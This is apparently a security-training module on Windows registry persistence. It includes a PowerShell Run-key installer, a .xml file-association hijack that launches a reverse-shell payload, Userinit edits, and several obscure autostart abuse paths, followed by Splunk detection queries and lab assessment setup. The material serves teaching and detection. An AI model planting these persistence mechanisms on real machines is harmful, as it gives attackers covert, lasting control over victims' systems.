|Registry Key| Description
|-|-|
|`HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run`| Runs a program or command on current user login.| 
|`HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce`| Runs the specified program/command only one time when the currently logged-in user logs in.|
|`HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run`|Runs the specified program/command on any of the user's logins.|
|`HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce`|Runs a specified program/command one time when an admin account logs in.|
|`HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnceEx`|Runs a specified program or command one time when an admin account logs in.|

## Is This a Common Threat?

Yes. In almost all of the attacks, `Registry Run` keys and `Startup` folders are the most commonly used techniques for malware persistence. We can see this used across thre main tiers of attackers:

- `Ransomware Giants`: [Ryuk](https://attack.mitre.org/software/S0446/) uses these keys to ensure it survives a reboot to continue encrypting files.
- `Nation-State Actors (APTs)`: Advanced groups like [APT41](https://attack.mitre.org/groups/G0096/) and the [Gamaredon Group](https://attack.mitre.org/groups/G0047/) use them for long-term, quiet spying.
- `General Malware`: Common "banker" trojans and loaders like [Emotet](https://attack.mitre.org/software/S0367/) and [Hancitor](https://attack.mitre.org/software/S0499/) use this technique because it is simple and reliable.

Here is an example of a real-world malware sample that has used multiple ways to achieve persistence. 

[Clambling](https://attack.mitre.org/software/S0660/) has established persistence in both ways, i.e., by adding a Registry run key and a Windows service. 

![Run Registry key will run the program on user logon](images/module-339-144.png)


## Adding Persistence using Run Key

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To perform the task in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-PC01</code> using the provided credentials. Also, login to remote machine <code>ACADEMY-PTCA-DC01</code> to check for task creation, traffic capture, and event logs.
</p>
    </div>
</div>


Let's understand this with a PowerShell script.

```powershell
function Install-RunKey {
    param(
        [Parameter(Mandatory=$true)]
        [string]$PayloadPath,

        [string]$Name
    )

    # Default name if not provided
    if (-not $Name) {
        $Name = "ProgramUpdate"
    }

    $RegPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"

    try {
        New-ItemProperty `
            -Path $RegPath `
            -Name $Name `
            -Value $PayloadPath `
            -PropertyType String `
            -Force | Out-Null

        Write-Host "[+] Persistence installed: HKCU\Software\Microsoft\Windows\CurrentVersion\Run\$Name"
        Write-Host "[+] Triggers on: User login"

        return @{
            method = "run_key"
            remove_command = "Remove-ItemProperty -Path '$RegPath' -Name '$Name'"
        }
    }
    catch {
        Write-Host "[-] Failed to install persistence: $_"
    }
}
```

Save it in a file named `Install-RunKey.ps1`. Let's run it in a PowerShell session and call the function with the path to the payload:

```powershell
PS C:\Users\Administrator\Desktop\practical\ps_reg> . .\Install-RunKey.ps1
PS C:\Users\Administrator\Desktop\practical\ps_reg> 
PS C:\Users\Administrator\Desktop\practical\ps_reg> Install-RunKey -PayloadPath "C:\Payload\ProgramUpdate.exe" 
PS C:\Users\Administrator\Desktop\practical\ps_reg> 
```

Download the payload from [here](https://cdn.services-k8s.prod.aws.htb.systems/content/questions/file/a1520f74-191f-449a-8125-d91bb71ab8a0-1774238418.zip) in the PwnBox, and transfer it to the Target (ACADEMY-PTCA-PC01) in the following location:

```shell
C:\Payload\ProgramUpdate.exe
```

Extract it using the password `P3n#31337@LOG`. 


The run key is added to trigger on user login. When the user logs in, `ProgramUpdate.exe` will automatically run.

![Run Registry key will run the program on user logon](images/module-339-145.png)

In the above technique, the registry keys belong to the current user (HKCU). If we have credentials for an administrator user, we can use the Local Machine registry locations (HKLM) instead of the current user. Then, the payload will be executed for all the users, no matter who logs in. Attackers prefer to add HKLM keys if they obtain elevated access.


## File Association Hijacking via Registry

In this technique, an attacker can modify Windows file association registry keys to change the way specific file types are opened. By changing the `shell\Open\command` value, an attacker can insert a custom command that executes a payload before launching the legitimate application. This allows arbitrary code execution whenever a user opens the targeted file type, while maintaining normal functionality to avoid suspicion. It is commonly used for persistence and maps to MITRE ATT&CK T1546.001 ([Change Default File Association](https://attack.mitre.org/techniques/T1546/001/)).

When a user double-clicks a file to open it, Windows knows the default program to open that file. We need to know where Windows keeps the associations for different file extensions. The default location is here in the Registry: 

```shell
HKLM\Software\Classes
```

Let's suppose we want to change the way `.xml` files open; we can navigate to the `HKLM\SOFTWARE\Classes\.xml` location to find out the program identifier for `.xml` files. 

![XML file opening method in Registry key](images/module-339-148.png)

Inside this key, we can see that the program identifier for `.xml` files is `xmlfile`. Let's open the `xmlfile` program identifier to find the actual program path that opens the XML files. For that, we need to explore the `HKLM\SOFTWARE\Classes\xmlfile\shell\Open\command` registry location.

![XML file opening method in Registry key](images/module-339-147.png)

The original handler that currently opens the `.xml` file is `Internet Explorer`.

![XML file opening method in Registry key](images/module-339-146.png)

Let's create the following `.bat` file and save it at `C:\ProgramData\Microsoft\Windows\xml\xmlfile.bat`. 

```shell
@echo off
start "" C:\Payload\ProgramUpdate.exe
start "" "C:\Program Files\Internet Explorer\iexplore.exe" %1
```

The file `C:\Payload\ProgramUpdate.exe` will initiate a reverse shell to DC01 upon execution.

We can now run the `reg add` command to update the value.

```shell
C:\> reg add "HKLM\SOFTWARE\Classes\xmlfile\shell\Open\command" /ve /t REG_SZ /d "cmd.exe /c C:\ProgramData\Microsoft\Windows\xml\xmlfile.bat \"%1\"" /f

The operation completed successfully.
```

We can verify in the Registry that the file association for XML files has been modified.

![XML file opening method in Registry key](images/module-339-150.png)

If we open an XML file now, we can notice that our payload also executes and initiates the reverse shell. This will happen every time an XML file is opened.

Let's see the demo below. 

![XML file opening demo](images/module-339-149.gif)

## Practical Task

Perform the `.txt` file Association Hijacking via the Registry.


# Execution Flow of Explorer.exe

After a user logs in, the `winlogon.exe` process loads the registry hive from the profile of the user logging on and maps it to HKCU. Winlogon next starts the shell by launching `userinit.exe`, which is responsible for setting up the user environment and the execution of `explorer.exe`, which provides the graphical interface. If we dig into the `explorer.exe` process activity, we will notice that this is the process responsible for the execution of registry run keys.

![Process tree showing Explorer.EXE spawning multiple runonce.exe instances and related beacon_* executables (HKLM/HKCU), alongside vmtoolsd.exe and vm3dservice.exe.](images/module-339-163.png)

At first, `Explorer` executes the `RunAllLogonTasks` function, which leads to the `ShouldProcessHKLMRunOnce` execution. `ShouldProcessHKLMRunOnce` collects information about `HKLM\RunOnce` tasks.  

![Decompiled function ShouldProcessHKLMRunOnce checking HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce via RegOpenKeyExW and querying subkeys/values.](images/module-339-162.png)

Besides the `RunOnce` registry, the `ShouldProcessHKLMRunOnce` function also verifies whether the `RunOnceEx` registry exists and retrieves its values as well. This is another `RunOnce` registry key that can be used for persistence, though, unlike the regular `RunOnce` registry key, it is not created by default.

![Decompiled function \_SHKeyHasSubkeys opening HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnceEx and using RegQueryInfoKeyW to check subkey count.](images/module-339-161.png)

Then, both the Local Machine RunOnce and RunOnceEx values will be executed using `runonce.exe` with the argument `/Explorer`.

![Decompiled code checking ShouldProcessHKLMRunOnce and IsUserAnAdmin, then locating runonce.exe in the Windows system directory.](images/module-339-160.png)

It is possible to execute a DLL using RunOnceEx’s Depend key. In this case, `runonce.exe` executes `rundll32.exe iernonce.dll,RunOnceExProcess`, and then `rundll32.exe` loads the DLL from the Depend registry key.

![Process Explorer view showing userinit.exe → Explorer.EXE → runonce.exe launching rundll32.exe (PID 3200) with command rundll32.exe iernonce.dll,RunOnceExProcess.](images/module-339-159.png)

After the Local Machine RunOnce execution, `explorer.exe` runs the `RunStartupAppsThreadProc` function in a separate thread, which handles the execution of other run key registries.

![Decompiled code enumerating startup entries by calling SHEnumRegApps on Software\Microsoft\Windows\CurrentVersion\RunOnce (highlighted).](images/module-339-158.png)

The `ProcessOldRunAndLoadEquals` function checks whether the `HKCU:\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows` registry exists and attempts to retrieve the `Load and Run` values to execute them with `_ExecuteOldEqualsLineWorker`, which calls the `shell32.dll` function `CommandLineToArgvW`. This is another registry persistence technique besides common run keys.

![Decompiled code opening HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows and reading the Load and Run values via RegOpenKeyExW/SHGetValueW.](images/module-339-157.png)

The `ProcessRun` function uses a while loop to enumerate the `Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run` and `Software\Microsoft\Windows\CurrentVersion\Run` values with the `SHEnumRegApps` function for both the Local Machine and Current User. While enumerating registry run keys, `SHEnumRegApps` also executes them with the same `shell32.dll` function `CommandLineToArgvW`.

![Decompiled ProcessRun function calling EnsureStartupTracker and looping through registry startup entries via SHEnumRegApps before running startup tasks.](images/module-339-156.png)

Besides the while loop we can also notice the `ProcessPackagedStartupTasks` and `ProcessRun6432` functions inside the `ProcessRun` function. `ProcessPackagedStartupTasks` is responsible for UWP startup task execution, and `ProcessRun6432` executes `SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run` registry values using `runonce.exe`.

![Decompiled ProcessRun6432 code checking HKLM\Software\Microsoft\Windows\CurrentVersion\Run, expanding %SystemRoot%\SysWOW64, then launching runonce.exe via SHCreateProcessWithArgs.](images/module-339-155.png)

After this, execution goes back to the `RunStartupAppsThreadProc` function where `_ProcessStartupGroup` and current user RunOnce registry will be executed.

![Decompiled code checking HasPerLogonActionBeenDone("StartupHasBeenRun"), then enumerating Software\Microsoft\Windows\CurrentVersion\RunOnce via SHEnumRegApps.](images/module-339-154.png)


The `_ProcessStartupGroup` function is responsible for executing programs located in the Windows Startup folders. It begins by obtaining pointers to the `ITEMIDLIST` structures corresponding to two special shell folders: Startup and Common Startup. This is accomplished through calls to `SHCloneSpecialIDList`, using their respective CSIDL identifiers (`0x7` for Startup and `0x18` for Common Startup).

After retrieving these folder identifiers, the function invokes `EnumFolder` to enumerate the contents of each directory. During the enumeration process, every item found within these folders is processed and executed via the `IContextMenu::InvokeCommand` method. This mechanism mirrors how Windows Explorer launches startup entries during user logon, allowing programs placed in these directories to automatically execute.

![Decompiled function \_ProcessStartupGroup cloning special folder ID lists (SHCloneSpecialIDList) and enumerating Startup folders via EnumFolder.](images/module-339-153.png)

The `SHCloneSpecialIDList` function is implemented as `SHGetSpecialFolderLocation` in `windows.storage.dll`. Both the Startup and CommonStartup values are retrieved from the `Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders` subkey. By default, the Startup special folder corresponds to `%USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`, and CommonStartup corresponds to `%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup`. The Startup and CommonStartup values in User Shell Folders can be changed to run executables at user logon from an arbitrary directory.

![Decompiled code opening HKLM\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders and retrieving a folder path from the registry.](images/module-339-152.png)

There is another subkey, Shell Folders, which is similar to User Shell Folders but is used for compatibility with very old versions of Windows (Windows NT 4.0 or earlier).

![Windows Registry Editor showing HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders with a list of shell folder values and their file paths (e.g., AppData, Desktop, Personal).](images/module-339-151.png)


# WinLogon (T1547.004)

During the Windows system boot, the Windows loader loads `Ntoskrnl.exe` and its dependencies to initialize executive subsystems, boot device drivers, prepare the system for native applications, and launch Smss.exe. Smss.exe, in its initial instance, starts a copy of itself for each session. For session 0, it loads the Windows subsystem driver (Win32k.sys) and initiates Csrss.exe and Wininit.exe, while other sessions start their own Csrss and Winlogon processes. Wininit.exe activates the Service Control Manager (SCM), Local Security Authority (LSASS), and Local Session Manager (LSM).

After SCM is launched, Winlogon waits for an interactive logon notification from the credential provider. Once the logon is received and validated, Winlogon loads a registry hive for the user logging on and maps it to HKCU. After that, it sets the user's environment variables in HKCU\Environment and sends notification to Service Components.

![Registry Editor showing HKLM\SYSTEM\CurrentControlSet\Control\Winlogon\Notifications\Configurations\Default with Winlogon notification event values (e.g., Logon, Logoff, StartShell) and their REG_SZ data.](images/module-339-168.png)

In an earlier version of Windows (prior to Windows Vista/Windows Server 2008), a notification was sent to the Winlogon notification packages registered in `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify`, and it was possible to register your own notification package DLL and use it as a persistence mechanism.


Then Winlogon starts the shell by launching the executable specified in the `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\WinLogon\Userinit` registry key.

![Decompiled code querying the Winlogon USERINIT registry value, then expanding environment strings for the default shell command.](images/module-339-167.png)

By default, the UserInit registry value points to `userinit.exe`. 

![Registry Editor showing HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon with the Userinit value highlighted as C:\Windows\system32\userinit.exe,.](images/module-339-166.png)

When winlogon retrieves the userinit registry value, it splits the userinit string by the “,” symbol and executes each value with `CreateProcessW`. The Userinit registry value can be abused to achieve persistence and run an arbitrary executable after system reboot.

![Process tree under System showing winlogon.exe spawning userinit.exe and the highlighted beacon_hklm_winlogon_userinit.exe.](images/module-339-165.png)


## Practical Task


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To perform the task in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-PC01</code> using the provided credentials. Also, login to remote machine <code>ACADEMY-PTCA-DC01</code> to check for task creation, traffic capture, and event logs.
</p>
    </div>
</div>


Edit the Userinit registry key and append `C:\ProgramData\Microsoft\Windows\userinit\userlogon.exe`. 

Then sign out and sign back in with the same user. The payload will also run when the user logins.

![Registry Editor at HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon showing the Userinit value being edited to append a payload path after C:\Windows\system32\userinit.exe.](images/module-339-164.png)

Analyze the activity and answer the questions based on your analysis.


# UserInit.exe (T1037.001, T1547.004)

UserInit.exe is a crucial Windows system process whose primary purpose is to set up the user environment with launching user shell and logon scripts execution. If we dig into Userinit internals, we will discover that at first Userinit attempts to retrieve the `UserInitLogonScript` and `UserInitMprLogonScript` environment variables.


![Decompiled code reading environment variables UserInitLogonServer, UserInitLogonScript, and UserInitMprLogonScript after an IsImmWorkerPresent check.](images/module-339-179.png)

Then the `RunLogonScriptSync` function will be executed to retrieve the `RunLogonScriptSync` value from either the `Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon` or `Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System` registry keys. Depending on the `RunLogonScriptSync` value, LogonScripts will be executed before or after the shell spawns. We can also notice that LogonScript environment variables are set to 0 with the `SetEnvironmentVariableW` call, which makes them similar to `RunOnce` registry keys.

![Decompiled code setting UserInitLogonServer, UserInitLogonScript, and UserInitMprLogonScript environment variables, then running logon scripts (RunLogonScript/RunMprLogonScripts) before starting the shell.](images/module-339-178.png)

The `RunLogonScript` function will look for the script name, retrieved from the `UserInitLogonScript` environment value, in the `C:\Windows\System32\repl\import\scripts\` folder (to create or modify this folder, administrator permissions are required) and execute it with `ShellExecuteExW`. On the other hand, the `RunMprLogonScripts` function will execute the script with a `CreateProcessW` call using the script path retrieved from the `UserInitMprLogonScript` environment variable. Both `UserInitLogonScript` and `UserInitMprLogonScript` can be used to execute executables, not just scripts.

After LogonScript execution (depending on the `RunLogonScriptSync` value), the shell will be started using `StartTheShell` function. At first, `StartTheShell` checks if safeboot’s `UseAlternativeShell` option is set; in that case, the `AlternateShell` value from the `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot` registry will be used as the shell.

![Decompiled StartTheShell function querying Safe Mode registry keys (...Control\SafeBoot\Option) for UseAlternateShell/AlternateShell and setting SEE_MASK_NOZONCHECKS.](images/module-339-177.png)

Then, the StartTheShell function makes a call to `IsTSAppCompatOn`, and if it is successful, Winlogon’s AppSetup registry value will be executed with the `ExecProcesses` function.

![Decompiled code setting SEE_MASK_NOZONCHECKS, checking IsImmWorkerPresent/IsTSAppCompatOn, then executing ExecProcesses("AppSetup").](images/module-339-176.png)

While there is not much information about `IsTSAppCompatOn`, we can find its implementation in `userinitext.dll`. IsTSAppCompatOn simply retrieves the `TsAppCompat` value from the `System\\CurrentControlSet\\Control\\Terminal Server` registry key. The `TsAppCompat` value indicates whether the system is running in application compatibility mode.

![Decompiled IsTSAppCompatOn function opening HKLM\System\CurrentControlSet\Control\Terminal Server and querying the TSAppCompat registry value.](images/module-339-175.png)


After `AppSetup`'s execution, the `StartTheShell` function will execute the shell. If the `AlternateShell` value is set, it will be executed with the `ExecApplication` function; otherwise, Winlogon’s shell value will be executed with `ExecProcesses`.

![Decompiled code running ExecProcesses("AppSetup"), optionally executing AlternateShell, then launching the shell via ExecProcesses("shell","explorer").](images/module-339-174.png)

When the ExecProcesses function is executed, it tries to retrieve the shell value from both the `Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon` and `Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System` registry keys. The `Shell` string will be split by the “,” symbol and each value will be executed with the `ExecApplication` function.

![Decompiled code checking a "shell" value for explorer/explorer.exe or ppishell.exe, then launching the command via ExecApplication.](images/module-339-173.png)

We can also notice `ExecProcesses`’s condition for the `vmapplet` value execution.

![Decompiled code checking for the "vmapplet" registry value and executing its command via ExecApplication.](images/module-339-172.png)

While UserInit doesn’t have a direct path to execute this registry value, UserInit’s main function contains a call to the `LoadRemoteFontsAndInitMiscWorker` function, which is also part of `userinittext.dll`. `LoadRemoteFontsAndInitMiscWorker` loads remote fonts and executes the `InitializeMisc` function. At first, `InitializeMisc` attempts to open the `HKCR\CLSID\{16d12736-7a9e-4765-bec6-f301d679caaa}` registry key, and if it is successful, `rover.dll`’s `RunMonitor` function will be executed using `rundll32.exe`. This can be abused for persistence if we create the CLSID registry key and our own `rover.dll` with a `RunMonitor` function.

![Decompiled code checking a CLSID registry key, launching rundll32.exe …\rover.dll,RunMonitor, then reading a Memory Manager value and calling ExecProcesses("vmapplet").](images/module-339-171.png)

Then, the `InitializeMisc` function retrieves the `TempPageFile` value using `RegQueryValueExW` from the `System\CurrentControlSet\Control\Session Manager\Memory Management` registry key. If `TempPageFile` is equal to “1”, then `ExecProcess` will execute Winlogon’s `vmapplet` registry value.


While it seems pretty straightforward to exploit this by setting Memory Management’s `TempPageFile` registry value, `smss.exe` deletes the `TempPageFile` value during paging file creation if page files are enabled. However, it is still possible to exploit it either by setting the Memory Management registry value `PagingFiles` to an empty string or by chaining `TempPageFile` value creation with another persistence technique after `smss.exe` cleans this registry value, but before `userinit` reads it.

![Sysinternals Process Monitor showing smss.exe deleting HKLM\System\CurrentControlSet\Control\Session Manager\Memory Management\TempPageFile (highlighted) and subsequent queries by Userinit.exe/wmiprvse.exe.](images/module-339-170.png)

After this, UserInit attempts to retrieve the `EnableProfileQuota` value from the `HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System` registry key, and if it is successful, UserInit will execute `proquota.exe`. This can also be exploited for persistence by setting registry key and placing a malicious executable as proquota.exe.

![Decompiled code opening HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System, reading EnableProfileQuota, and running proquota.exe if enabled.](images/module-339-169.png)


# Detection of Registry Persistence

## Detect Persistence using Registry Keys

This search aims to detect newly created or modified Windows Registry keys that may be used to achieve persistence.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode IN (12,13) TargetObject IN (
"*Software\\Microsoft\\Windows\\CurrentVersion\\Run\\*",
"*Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\*",
"*Software\\Microsoft\\Windows\\CurrentVersion\\RunOnceEx\\*",
"*Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\Load*",
"*Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\Run",
"*Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run\\*",
"*SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run\\*",
"*Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders\\Startup",
"*Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders\\Common Startup",
"*Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\AppSetup",
"*Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\shell",
"*Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\shell",
"*Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\vmapplet",
"*SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\WinLogon\\Userinit*",
"*Environment\\UserInitLogonScript",
"*Environment\\UserInitMprLogonScript",
"*CLSID\\{16d12736-7a9e-4765-bec6-f301d679caaa}*",
"*Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableProfileQuota*")
| table _time, host, user, EventDescription, process_path, TargetObject, Details
```

![Splunk table showing reg.exe on DC01 (user Administrator) setting multiple persistence-related registry values (UserInitMprLogonScript, User Shell Folders Startup/Common Startup, and HKCU/HKLM Run/RunOnce) to C:\Payload\... executables and scripts.](images/module-339-181.png)

For detection, we used only the registry keys we analyzed before, but there are many more of them that you can discover while going through the Autoruns Sysinternals tool (uncheck Hide Empty Locations).

![Sysinternals Autoruns with the Options menu open, showing “Hide Windows Entries” checked.](images/module-339-180.png)

## Detect File Creation in Startup or UserInitLogonScript Folders

This search aims to detect newly created files in the Startup folder or UserInitLogonScript’s related folder.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=11 TargetFilename IN ("*\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup*","*\\Microsoft\\Windows\\Start Menu\\Programs\\Startup*","C:\\Windows\\system32\\repl\\import\\scripts\\*")
| table _time, host, user, EventDescription, Image, TargetFilename
```

![Splunk results for Sysmon Event ID 11 (FileCreate) showing powershell.exe (Administrator on DC01) creating beacon_windows_startup.exe in Windows Startup folders and beacon.exe in C:\Windows\System32\repl\import\scripts.](images/module-339-182.png)

## Detect Persistence Process Execution

Identify process creation events related to the Startup Folder, UserInitLogonScript, RunMonitor, or ProfileQuota persistence.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 Image IN ("*\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup*","*\\Microsoft\\Windows\\Start Menu\\Programs\\Startup*","C:\\Windows\\system32\\repl\\import\\scripts\\*") OR process IN ( "*rover.dll,RunMonitor*","*proquota.exe")
| table _time, host, user, EventDescription, process, Image, TargetFilename
```

![Splunk results for Sysmon Event ID 1 (process creation) showing Administrator on DC01 running beacon_user_startup.exe and beacon_windows_startup.exe from Windows Startup folders.](images/module-339-183.png)

## Detect Persistence Process Execution - Uncommon Child

This search aims to detect uncommon child processes of the Winlogon and UserInit processes based on the Process Creation Security Log ([Event ID 4688](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688)).


```spl
index=main EventCode=4688 source="XmlWinEventLog:Security" (parent_process=*winlogon.exe AND NOT process IN (*\\userinit.exe,"*\\LogonUI.exe*","*\\dwm.exe","*\\fontdrvhost.exe","*\\wlrmdr.exe*")) OR (parent_process=*userinit.exe AND NOT process_path="C:\\Windows\\Explorer.EXE")
| table _time, host, user, process, process_id, parent_process, parent_process_id
```

![Splunk results for Windows Security Event ID 4688 on DC01 showing winlogon.exe → userinit.exe spawning proquota.exe, cmd.exe /c UserInitMprLogonScript.bat, and multiple beacon_* executables (including one launching win32calc.exe).](images/module-339-186.png)

## Detect Remote Registry Access

It is possible to access and modify the registry on the remote machine. In this case, the `RemoteRegistry` RPC service (`svchost.exe -k localService -p -s RemoteRegistry`) will be handling RPC requests to the WINREG endpoint using the Windows Remote Registry Protocol.

![Administrator Command Prompt showing whoami output corp\administrator, then reg query \\dc01.corp.local\HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run listing SecurityHealth and VMware User Process startup entries.](images/module-339-185.png)

The following screenshot displays the traffic captured in Wireshark. 

![Wireshark packet list showing DCE/RPC traffic between 192.168.127.132 and 192.168.127.185 (ports 135/445), including RPC_NETLOGON, WINREG (OpenHKLM/OpenHKU with NTLMSSP user Administrator), and DRSUAPI requests.](images/module-339-184.png)

We can build a search to detect access to the remote registry using Zeek DCE/RPC logs by looking for RPC calls to winreg endpoint.

```spl
index="zeek" sourcetype=bro_dce_rpc endpoint=winreg
| table _time, src_ip, dest_ip, dest_port, endpoint, named_pipe, operation
```

![Splunk table of Zeek DCE/RPC winreg events showing 10.0.10.50 → 10.0.10.20 over port 445 (\\PIPE\\winreg) with operations like BaseRegQueryInfoKey and BaseRegEnumValue.](images/module-339-187.png)


# Scheduled Tasks Persistence Assessment
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Scroll to the bottom of this section and click on 
            "<code>Click here to spawn the target system!</code>" to start the 
            <code>ACADEMY-PTCA-DC01</code> machine. Once the target is running, you can complete this skills assessment directly on the target system.
        </p>
    </div>
</div>

---
## Context

You are tasked with performing an investigation where an attacker used persistence techniques to persist through scheduled tasks. The attack occurred between `November 29, 2023` (time 23:27:00.000) and `November 30, 2023` (time 11:25:00.000). Using Splunk, design detection queries to answer the questions below. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>.</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">As with the previous example Splunk queries that were showcased, the index to use for the entire skills assessment remains <code>main</code>.</p>
    </div>
</div>

--- 
## Optional firewall setting

To access the Splunk web interface from the workstation (pwnbox) outside the RDP session, after starting the Splunk daemon, we can use `netsh` to add a firewall rule allowing inbound connections on port `8000` (`http://10.XX.XX.XX:8000/en-US/app/search`).

```powershell
PS C:\Users\Administrator> netsh advfirewall firewall add rule name="Splunk Web 8000" dir=in action=allow protocol=TCP localport=8000

Ok.
```


# Services and Registry Persistence Assessment
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Scroll to the bottom of this section and click on 
            "<code>Click here to spawn the target system!</code>" to start the 
            <code>ACADEMY-PTCA-PC01</code> machine. Once the target is running, you can complete this skills assessment directly on the target system.
        </p>
    </div>
</div>

---

## Context

You are responsible for analyzing an attack that involved persistence through Windows services and various registry persistence techniques. The attack occurred on `January 3, 2024`, between `08:20:00.000` and `08:29:00.000`. Using Splunk, build detection rules to answer the questions below.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>.</p>
    </div>
</div>

---

## Optional firewall setting

To access the Splunk web interface from the workstation (pwnbox) outside the RDP session, after starting the Splunk daemon, we can use `netsh` to add a firewall rule allowing inbound connections on port `8000` (`http://10.XX.XX.XX:8000/en-US/app/search`).

```powershell
PS C:\Users\Administrator> netsh advfirewall firewall add rule name="Splunk Web 8000" dir=in action=allow protocol=TCP localport=8000

Ok.
```


